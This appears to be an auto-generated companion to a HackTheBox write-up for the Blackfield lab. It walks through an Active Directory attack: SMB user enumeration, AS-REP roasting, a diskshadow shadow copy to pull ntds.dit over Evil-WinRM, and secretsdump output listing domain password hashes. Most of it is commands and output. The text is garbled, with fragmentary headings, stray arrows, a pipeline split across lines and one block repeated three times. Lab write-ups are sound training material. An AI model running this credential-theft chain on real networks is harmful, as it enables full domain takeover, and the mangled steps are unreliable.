# Blackfield - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6514F538E832198B`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Blackfield/blackfield-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Blackfield/blackfield-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Blackfield - Write-up.

## Concept

Public write-up for Blackfield - Write-up.

## Objective

Reproduce the documented solution for Blackfield - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- :
- We can save all profiles to a file:
- 2020-10-03
- native upload feature.

## Tools

nmap, python, strings, file, john, smbclient, impacket, evil-winrm

## Phases

### analysis: :

→ , , → , → → ,

```bash
Nmap scan report for {target_ip}
Host is up (0.026s latency).
Not shown: 65527 filtered ports
PORT
STATE SERVICE
VERSION
53/tcp
open domain?
| fingerprint-strings:
|
DNSVersionBindReqTCP:
|
version
|_
bind
88/tcp
open kerberos-sec Microsoft Windows Kerberos (server time: 2020-09-18 03:48:25Z)
135/tcp open msrpc
Microsoft Windows RPC
389/tcp open ldap
Microsoft Windows Active Directory LDAP (Domain:
BLACKFIELD.local0., Site: Default-First-Site-Name)
```

**Expected:** # Nmap 7.80 scan initiated Thu Sep 17 22:39:53 2020 as: nmap -sSVC -p- -oA nmap_full -v
{target_ip}
...
445/tcp open microsoft-ds?
593/tcp open ncacn_http
Microsoft Windows RPC over HTTP 1.0
3268/tcp open ldap
Microsoft Windows Active Directory LDAP (Domain:
BLACKFIELD.local0., Site: Default-First-Site-Name)
...
5985/tcp open http
Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
1 service unrecognized despite returning data. If you know the service/version, please submit
the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
...
SF-Port53-TCP:V=7.80%I=7%D=9/17%Time=5F63CA20%P=x86_64-unknown-linux-gnu%r

### analysis: We can save all profiles to a file:

→ ,

**Expected:** $
printf
%s
'dir'
//{target_ip}/profiles$
''
sed
'1,3d;$d'
cut
-d
' '
-f 3 -s
|
smbclient
|
|
> profiles.txt

### analysis: 2020-10-03

→ ,

**Expected:** $ GetNPUsers.py blackfield.local/ -usersfile profiles.txt -outputfile hash.txt -dc-ip
{target_ip} -format john
...
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
...
[-] User audit2020 doesn't have UF_DONT_REQUIRE_PREAUTH set
...
[-] User svc_backup doesn't have UF_DONT_REQUIRE_PREAUTH set
...
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)

### exploitation: native upload feature.

→ , → ,

**Expected:** *Evil-WinRM* PS C:\Users\svc_backup\Videos> upload
/home/noraj/CTF/HackTheBox/machines/Blackfield/diskshadow.txt
...
Info: Uploading /home/noraj/CTF/HackTheBox/machines/Blackfield/diskshadow.txt to
C:\Users\svc_backup\Videos\diskshadow.txt

### analysis: .

, → → , → , → ,

**Expected:** *Evil-WinRM* PS C:\Users\svc_backup> diskshadow.exe /s
C:\Users\svc_backup\Videos\diskshadow.txt
...
Microsoft DiskShadow version 1.0
Copyright (C) 2013 Microsoft Corporation
On computer: DC01, 9/21/2020 12:12:50 AM
...
-> set context persistent nowriters
-> add volume c: alias noraj
-> create
Alias noraj for shadow ID {eef6f0be-3c60-4e69-985d-3bc400a24ff1} set as environment variable.
Alias VSS_SHADOW_SET for shadow set ID {12b5d80f-4368-4727-a02b-1b22f5e020ef} set as
environment variable.
...
Querying all shadow copies with the shadow copy set ID {12b5d80f-4368-4727-a02b-1b22f5e020ef}
...
* Shadow copy ID = {eef6f0be-3c60-4e69-985d-3bc400a24ff1}
%noraj%
- Shadow copy set: {12b5d80f-4368-4727-a02b-1b22f5e020ef}
%VSS_SHADOW_SET%
...
- Original count of shadow copies = 1
- Original volume name: \\?\<REDACTED_FLAG>\
[C:\]
...
- Creation time: 9/21/2020 12:12:51 AM
- Shadow copy device name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1
- Originating machine: DC01.BLACKFIELD.local
- Service machine: DC01.BLACKFIELD.local
- Not exposed
- Provider ID: {b5946137-7b9f-4925-af80-51abd60b20d5}
- Attributes: No_Auto_Release Persistent No_Writers Differential
..

### analysis: native download feature.

, → , →

**Expected:** *Evil-WinRM* PS C:\Users\svc_backup\Videos> download ntds.dit
/home/noraj/CTF/HackTheBox/machines/Blackfield/ntds.dit
...
Info: Downloading C:\Users\svc_backup\Videos\ntds.dit to
/home/noraj/CTF/HackTheBox/machines/Blackfield/ntds.dit
...
Info: Download successful!
...
`
...
`
...
default
$ secretsdump.py -ntds ntds.dit -system system.hive LOCAL
Impacket v0.9.21 - Copyright 2020 SecureAuth Corporation
...
[*] Target system bootKey: 0x73d83e56de8961ca9f243e1a49638393
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 35640a3fd5111b93cc50e3b4e255ff8c
[*] Reading and decrypting hashes from ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:184fb5e5178480be64824d4cd53b99ee:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:65557f7ad03ac340a7eb12b9462f80d6:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:d3c02561bba6ee4ad6cfd024ec8fda5d:::
audit2020:1103:aad3b435b51404eeaad3b435b51404ee:c95ac94a048e7c29ac4b4320d7c9d3b5:::
support:1104:aad3b435b51404eeaad3b435b51404ee:cead107bf11ebc28b3e6e90cde6de212:::
BLACKFIELD.local\BLACKF

### analysis: native download feature. (command 2)

, → , →

**Expected:** *Evil-WinRM* PS C:\Users\svc_backup\Videos> download ntds.dit
/home/noraj/CTF/HackTheBox/machines/Blackfield/ntds.dit
...
Info: Downloading C:\Users\svc_backup\Videos\ntds.dit to
/home/noraj/CTF/HackTheBox/machines/Blackfield/ntds.dit
...
Info: Download successful!
...
`
...
`
...
default
$ secretsdump.py -ntds ntds.dit -system system.hive LOCAL
Impacket v0.9.21 - Copyright 2020 SecureAuth Corporation
...
[*] Target system bootKey: 0x73d83e56de8961ca9f243e1a49638393
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 35640a3fd5111b93cc50e3b4e255ff8c
[*] Reading and decrypting hashes from ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:184fb5e5178480be64824d4cd53b99ee:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:65557f7ad03ac340a7eb12b9462f80d6:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:d3c02561bba6ee4ad6cfd024ec8fda5d:::
audit2020:1103:aad3b435b51404eeaad3b435b51404ee:c95ac94a048e7c29ac4b4320d7c9d3b5:::
support:1104:aad3b435b51404eeaad3b435b51404ee:cead107bf11ebc28b3e6e90cde6de212:::
BLACKFIELD.local\BLACKF

### analysis: native download feature. (command 3)

, → , →

**Expected:** *Evil-WinRM* PS C:\Users\svc_backup\Videos> download ntds.dit
/home/noraj/CTF/HackTheBox/machines/Blackfield/ntds.dit
...
Info: Downloading C:\Users\svc_backup\Videos\ntds.dit to
/home/noraj/CTF/HackTheBox/machines/Blackfield/ntds.dit
...
Info: Download successful!
...
`
...
`
...
default
$ secretsdump.py -ntds ntds.dit -system system.hive LOCAL
Impacket v0.9.21 - Copyright 2020 SecureAuth Corporation
...
[*] Target system bootKey: 0x73d83e56de8961ca9f243e1a49638393
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 35640a3fd5111b93cc50e3b4e255ff8c
[*] Reading and decrypting hashes from ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:184fb5e5178480be64824d4cd53b99ee:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:65557f7ad03ac340a7eb12b9462f80d6:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:d3c02561bba6ee4ad6cfd024ec8fda5d:::
audit2020:1103:aad3b435b51404eeaad3b435b51404ee:c95ac94a048e7c29ac4b4320d7c9d3b5:::
support:1104:aad3b435b51404eeaad3b435b51404ee:cead107bf11ebc28b3e6e90cde6de212:::
BLACKFIELD.local\BLACKF

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Blackfield/blackfield-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Blackfield/blackfield-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
